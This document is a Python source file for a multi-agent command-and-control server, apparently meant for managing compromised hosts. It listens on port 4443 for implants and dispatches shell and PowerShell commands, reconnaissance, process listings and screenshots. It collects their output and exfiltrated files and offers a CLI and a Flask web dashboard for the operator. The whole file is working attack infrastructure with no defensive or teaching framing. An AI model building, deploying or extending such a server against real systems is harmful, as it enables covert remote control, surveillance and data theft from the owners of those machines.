#!/usr/bin/env python3
"""Python multi-agent C2 server + web operator dashboard. TLS + length-prefixed JSON."""
import asyncio
import json
import logging
import struct
import ssl
import uuid
import threading
import time
from pathlib import Path
from collections import defaultdict

logging.basicConfig(filename="c2_audit.log", level=logging.INFO, format="%(asctime)s %(message)s")
log = logging.getLogger("c2")

sessions = {}          # agent_id -> {writer, addr, hostname}
outputs = defaultdict(list)  # agent_id -> [{ts, cmd, out}]
current = None
loop = None

async def handle_agent(reader, writer):
    addr = writer.get_extra_info("peername")
    aid = None
    try:
        while True:
            hdr = await reader.readexactly(4)
            ln = struct.unpack(">I", hdr)[0]
            body = await reader.readexactly(ln)
            try:
                frame = json.loads(body.decode())
            except Exception as e:
                log.warning(f"bad frame from {aid}: {e}")
                continue
            ftype = frame.get("type")
            if ftype == "auth":
                aid = frame.get("agent_id") or uuid.uuid4().hex[:8]
                sessions[aid] = {"writer": writer, "addr": str(addr), "hostname": frame.get("hostname", "")}
                log.info(f"auth {aid} from {addr}")
                print(f"[+] agent {aid} connected from {addr}")
                await send_frame(writer, {"type": "auth_ok", "agent_id": aid})
            elif ftype == "pong":
                sessions.get(aid, {})["last"] = time.time()
            elif ftype == "result":
                out = frame.get("output") or (frame.get("file_b64", "")[:64] + "...")
                print(f"\n[{aid}] {out}\n")
                if aid:
                    outputs[aid].append({"ts": time.strftime("%H:%M:%S"), "cmd": "result", "out": out})
                    if len(outputs[aid]) > 100:
                        outputs[aid] = outputs[aid][-100:]
                log.info(f"result {aid} size={len(frame.get('output',''))}")
    except Exception as e:
        log.info(f"agent {aid} gone: {e}")
    finally:
        if aid in sessions:
            del sessions[aid]
            print(f"[-] agent {aid} disconnected")
        try:
            writer.close()
            await writer.wait_closed()
        except Exception:
            pass

async def send_frame(writer, obj):
    data = json.dumps(obj, separators=(",", ":")).encode()
    writer.write(struct.pack(">I", len(data)) + data)
    await writer.drain()

async def dispatch(agent_id, mode, cmd):
    if agent_id not in sessions:
        return False
    frame = {"type": "exec", "mode": mode}
    if cmd:
        frame["cmd"] = cmd
    await send_frame(sessions[agent_id]["writer"], frame)
    outputs[agent_id].append({"ts": time.strftime("%H:%M:%S"), "cmd": f"{mode} {cmd}", "out": "(pending)"})
    log.info(f"sent {frame} to {agent_id}")
    return True

async def cli():
    global current
    print("commands: agents | use <id> | sysinfo | pslist | recon | screenshot | cmd <...> | ps <...> | exit")
    while True:
        line = await asyncio.get_event_loop().run_in_executor(None, input, "c2> ")
        line = line.strip()
        if not line:
            continue
        parts = line.split(maxsplit=1)
        cmd = parts[0]
        arg = parts[1] if len(parts) > 1 else ""
        if cmd == "agents":
            print(list(sessions.keys()))
        elif cmd == "use":
            current = arg
            print(f"using {current}")
        elif cmd == "exit":
            break
        elif current and current in sessions:
            if cmd in ("sysinfo", "pslist", "recon", "screenshot"):
                await dispatch(current, cmd, "")
            elif cmd == "cmd":
                await dispatch(current, "cmd", arg)
            elif cmd == "ps":
                await dispatch(current, "ps", arg)
            else:
                await dispatch(current, "cmd", line)
        else:
            print("no agent selected (use <id>)")

def start_web(port=8080):
    try:
        from flask import Flask, jsonify, request, render_template
    except ImportError:
        print("Flask not installed; web dashboard disabled (pip install flask)")
        return
    app = Flask(__name__, template_folder="templates", static_folder="static")

    @app.route("/")
    def index():
        return render_template("dashboard.html")

    @app.route("/api/agents")
    def api_agents():
        return jsonify([
            {"id": k, "hostname": v.get("hostname"), "addr": v.get("addr")}
            for k, v in list(sessions.items())
        ])

    @app.route("/api/output/<aid>")
    def api_output(aid):
        return jsonify(outputs.get(aid, []))

    @app.route("/api/command", methods=["POST"])
    def api_command():
        data = request.get_json(force=True)
        aid = data.get("agent_id")
        mode = data.get("mode", "cmd")
        cmd = data.get("cmd", "")
        if not aid or aid not in sessions:
            return jsonify({"ok": False, "error": "no such agent"}), 404
        if loop and loop.is_running():
            asyncio.run_coroutine_threadsafe(dispatch(aid, mode, cmd), loop)
        return jsonify({"ok": True})

    print(f"dashboard http://127.0.0.1:{port}")
    app.run(host="127.0.0.1", port=port, threaded=True, use_reloader=False)

async def main():
    global loop
    loop = asyncio.get_running_loop()
    ctx = None
    if Path("server.crt").is_file() and Path("server.key").is_file():
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain("server.crt", "server.key")
        print("TLS enabled")
    else:
        print("TLS disabled (no server.crt/server.key)")
    server = await asyncio.start_server(handle_agent, "0.0.0.0", 4443, ssl=ctx)
    print("listening 4443")
    threading.Thread(target=start_web, kwargs={"port": 8080}, daemon=True).start()
    asyncio.create_task(cli())
    async with server:
        await server.serve_forever()

if __name__ == "__main__":
    asyncio.run(main())
